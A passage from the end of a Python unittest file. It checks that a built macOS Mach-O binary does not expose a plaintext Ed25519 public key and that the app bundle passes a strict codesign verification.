        self.assertNotIn(pub_hex.lower().encode("ascii"), macho_bytes.lower(), "Mach-O binary must NOT expose plaintext Ed25519 public key!")

        cs = subprocess.run(["/usr/bin/codesign", "-v", "--deep", "--strict", str(app_dir)], capture_output=True, text=True)
        self.assertEqual(cs.returncode, 0, cs.stderr)


if __name__ == "__main__":
    unittest.main(verbosity=2)
